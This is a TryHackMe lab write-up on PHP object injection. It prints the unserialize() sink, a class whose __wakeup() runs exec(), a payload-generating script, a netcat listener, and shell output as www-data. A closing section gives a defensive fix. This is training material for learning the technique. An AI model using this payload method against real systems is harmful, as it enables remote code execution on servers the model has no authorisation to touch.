---
title: "TryHackMe: Insecure Deserialization — PHP Object Injection to RCE"
description: "A confirmed PHP Object Injection chain — request-controlled Base64 input into unserialize(), an automatic __wakeup() that calls exec(), and a verified reverse shell as www-data — plus notes on where a parallel Laravel/PHPGGC gadget-chain exercise stopped short of confirmed impact."
date: 2026-12-10
categories: [TryHackMe, Web, Whitebox]
tags: [insecure-deserialization, php-object-injection, rce, gadget-chains]
severity: Critical
draft: false
---

<!--
  Based on the author's own lab notes from the TryHackMe Insecure
  Deserialization room (see https://github.com/0xenamulhq/WEB1-Certification-Preparation,
  WEB1-Path/03-Advanced-Server-Side/01.Insecure-Deserialization.md). The
  room's second practical (Laravel + PHPGGC) is included as methodology
  only — the original notes mark its exploitation evidence incomplete, and
  this write-up keeps that distinction rather than reporting it as a
  confirmed exploit.
-->

**Target:** `http://10.49.129.201/case2/` · **Vulnerability class:** PHP Object Injection (insecure deserialization) · **Tools:** PHP CLI (payload generation), Netcat

Deserializing untrusted data is dangerous not because of what the format itself does, but because of what reconstructing an object can trigger along the way. We found an endpoint that took external input, decoded it, and handed it straight to `unserialize()` — and from there, confirming real code execution took three small, independently-verified steps.

## 1. Finding the deserialization sink

The target exposed two GET parameters on the same endpoint — `encode`, which produced the application's own serialized data, and `decode`, which took external input and reconstructed an object from it:

```http
GET /case2/?decode=BASE64_PAYLOAD HTTP/1.1
Host: 10.49.129.201
```

The server-side logic behind `decode` was straightforward, and immediately the only thing worth chasing:

```php
if (isset($_GET['decode'])) {
    $serializedData = base64_decode($_GET['decode']);
    unserialize($serializedData);
}
```

Request-controlled data, decoded and handed directly to `unserialize()` with nothing in between. That's the sink. The next question was simply: which class does the application have available that makes reconstructing it dangerous?

## 2. Identifying the class and its dangerous __wakeup()

Reading through the application's included `test.php`, we found the class the endpoint was built to receive:

```php
class MaliciousUserData {
    public $command = 'some command';

    public function __wakeup() {
        exec($this->command);
    }
}
```

`__wakeup()` is one of PHP's magic methods — it runs automatically the moment PHP reconstructs an object of this class during `unserialize()`, with no explicit call needed from us. This one calls `exec()` on a property we fully control. The vulnerability chain was now obvious end to end:

```text
decode parameter → base64_decode() → unserialize() → object reconstruction → __wakeup() → exec($this->command)
```

## 3. Generating a correct payload and getting a shell

PHP's serialization format embeds exact length fields for the class name, each property name, and each value — hand-writing that is a good way to produce a silently malformed payload. We let PHP generate it instead:

```php
<?php
class MaliciousUserData {
    public $command;
}
$obj = new MaliciousUserData();
$obj->command = "<reverse-shell one-liner pointed at our listener>";
echo base64_encode(serialize($obj));
?>
```

With a listener running on our AttackBox first:

```bash
nc -nvlp 4444
```

...we submitted the resulting Base64 string as the `decode` parameter. The listener caught a connection, and we verified it landed exactly where the vulnerability predicted, rather than just assuming a connection meant success:

```bash
pwd
```

```text
/var/www/html/case2
```

```bash
whoami
```

```text
www-data
```

`pwd` confirmed the shell was running inside the vulnerable application's own directory — proof this was the actual target, not a stray connection from somewhere else. `whoami` confirmed the execution account: `www-data`, a restricted web-server account on this Debian/Ubuntu-style target, not root. Command execution and privilege escalation are two separate outcomes, and only the first was demonstrated here.

## A parallel exercise that didn't reach confirmed impact: Laravel + PHPGGC

The room's second practical moves from a hand-written vulnerable class to **PHPGGC** (PHP Generic Gadget Chains), a tool that builds serialized payloads for gadget chains that already exist inside real frameworks and dependencies — no custom vulnerable class required. We worked through the setup: identifying an XSRF-protected Laravel endpoint, confirming an XSRF token alone proves nothing about deserialization, and sending a request with PHPGGC-style payload data. The response we got back started with `root` on its own line, which is suggestive but not conclusive — we hadn't yet confirmed the exact gadget chain used, the target's actual command-execution result, or which user the hypothetical execution would run as. Rather than round that up to a second confirmed RCE, it stays here as exactly what it was: a methodology worth knowing, with evidence that didn't clear the bar the first practical did.

## Conclusion

1. An endpoint passed request-controlled, Base64-decoded input directly to `unserialize()` with no validation in between.
2. The available `MaliciousUserData` class's `__wakeup()` called `exec()` on a fully attacker-controlled property, triggered automatically on object reconstruction.
3. A PHP-generated (not hand-written) serialized payload, submitted as the `decode` parameter, produced a verified reverse shell — confirmed via `pwd` and `whoami`, not just a listener connection.
4. A parallel Laravel/PHPGGC gadget-chain exercise demonstrated the broader technique but didn't produce evidence meeting the same confirmation bar, and is reported as such rather than rounded up.

The underlying lesson holds regardless of which practical you look at: the danger in deserialization isn't the format, it's that reconstructing an object can execute code as a side effect, and that side effect doesn't care whether the vulnerable class was written by the application or assembled by a tool from existing framework internals. The fix is the same either way — don't deserialize untrusted data with a native, object-instantiating deserializer. Use a data-only format like JSON and build objects explicitly from validated fields.

## References

- [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [PHPGGC — PHP Generic Gadget Chains](https://github.com/ambionics/phpggc)
- The private study workspace's Insecure Deserialization page, which covers both practicals alongside the full source-to-sink mental model and a wider set of magic-method and gadget-chain defences.
